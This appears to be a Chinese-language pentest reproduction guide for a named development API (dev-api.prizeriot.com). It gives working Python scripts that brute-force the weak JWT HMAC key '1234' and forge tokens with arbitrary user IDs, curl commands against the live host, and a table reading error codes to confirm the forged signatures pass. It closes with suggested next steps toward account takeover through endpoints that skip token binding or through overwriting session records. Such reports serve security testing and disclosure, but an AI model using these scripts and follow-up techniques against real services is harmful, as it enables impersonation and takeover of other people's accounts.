# prizeriot dev-api JWT HS256 弱密钥 1234 —— 离线恢复 + 伪造

## 0. 前置
- 目标：`https://dev-api.prizeriot.com`（dev 玩家后端，`/api/v1/*`）
- 任一**真实 dev** accessToken（dev 注册链路 verify-email 响应里的 `accessToken`，或 dev 登录返回）
- python3（标准库即可，无需 pyjwt）

样本 token payload 结构（本次样本，token 已脱敏）：
```
header : {"alg":"HS256","typ":"JWT"}
payload: {"userId":2844,"username":"PIYUSH","type":"login","iat":<ts>,"exp":<ts+30d>}
格式   : <b64url(header)>.<b64url(payload)>.<b64url(hmac_sha256(key, header.payload))>
```

## 1. 取样本 token
```bash
# 用真实 dev 会话打任意需鉴权接口，或从注册/verify-email 响应体里取 accessToken
curl -sS --noproxy '*' "https://dev-api.prizeriot.com/api/v1/user" \
  -H "Authorization: Bearer <DEV_ACCESS_TOKEN>"
# 期望 200 + 用户信息
```

## 2. 离线恢复密钥（字典/穷举）
```bash
python3 - <<'PY'
import hmac, hashlib, base64
TOKEN = "<DEV_ACCESS_TOKEN>"   # 真实样本
h, p, s = TOKEN.split('.')
signing_input = (h + '.' + p).encode()
want = base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

# 候选：4 位数字 + 常见 JWT 弱口令字典
cands = [str(i).zfill(4) for i in range(10000)] + [
    'secret','secretkey','jwt','jwtsecret','password','changeme','test','dev','prizeriot','prizeriot123'
]
for k in cands:
    if hmac.new(k.encode(), signing_input, hashlib.sha256).digest() == want:
        print("HIT:", k); break
else:
    print("no hit")
# 本目标输出: HIT: 1234
PY
```
判据：`HIT` 命中即密钥；再用命中密钥重签同一 header.payload，结果的第三段必须与真实 token **逐字节一致**。

> 本次同时用自写 C（CommonCrypto HMAC）穷举器交叉验证，结论一致，排除 python 侧误差。

## 3. 伪造任意 claims 并验证签名被接受
```bash
python3 - <<'PY'
import hmac, hashlib, base64, json, time
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b'=').decode()
KEY = b"1234"
def forge(claims):
    h = b(json.dumps({"alg":"HS256","typ":"JWT"}, separators=(',',':')).encode())
    p = b(json.dumps(claims, separators=(',',':')).encode())
    sig = b(hmac.new(KEY, (h+'.'+p).encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

now = int(time.time())
tok = forge({"userId": 9, "username": "probe", "type": "login", "iat": now, "exp": now+2592000})
print(tok)
PY

curl -sS --noproxy '*' -i "https://dev-api.prizeriot.com/api/v1/user" \
  -H "Authorization: Bearer <FORGED_TOKEN>"
```

### 判读（本目标实测）
| 场景 | 响应 | 含义 |
|---|---|---|
| 伪造 uid=9（该用户有活动会话） | `401 {"error":"SimultaneousLogin","code":3026}` | **签名已通过**，被 per-user 当前 token 绑定拦住 |
| 伪造 uid=1..8 / 10..30（无会话或不存在） | `401 {"error":"InvalidToken","code":3025}` | 无法区分"签名错"与"用户无会话"，需与下一条对照 |
| 不带 token | `401 code 3025` | 同上，作为基线 |
| 用错误密钥伪造 | `401 code 3025` | 对照，证明 3026 不是因为签名错 |

结论：`3026 ≠ 签名失败`。服务端先验签、再查"该用户当前 token"，命中不同即 SimultaneousLogin。
因此**签名伪造成立**，但**不能立即接管已有会话的账号**。

## 4. 影响与后续可打点
- 密钥失守本身即可判定（medium）：任何一处用同一密钥签发/校验、但不做 per-user 绑定的接口，都可直接冒充。
- 可尝试的延伸：
  - 找只做 `jwt.verify()`、不做当前 token 比对的接口（如重置密码、邮件验证、导出类接口）；
  - 若能清空/覆盖某用户的"当前 token"字段（如重发登录、登出接口缺陷），伪造 token 即变成有效会话；
  - 若有任意读写该会话表的越权/注入，直接写入伪造 token 的哈希即可。
- 生产：`https://api.prizeriot.com` 的 token 对同一字典全不命中 → **仅 dev 环境密钥弱**，不要拿 dev 密钥去打 prod。

## 5. 常见失败原因
1. 用 prod token 做样本穷举 → 永远不命中（prod 密钥正常）。
2. 看到 3026 就判定"伪造失败" → 误判；3026 恰恰说明验签通过。
3. 样本 token 被新登录顶掉后原 token 失效，重签对比时注意用同一份 header.payload。
4. base64url 未去 padding / 用错 alphabet，比对永远不等。
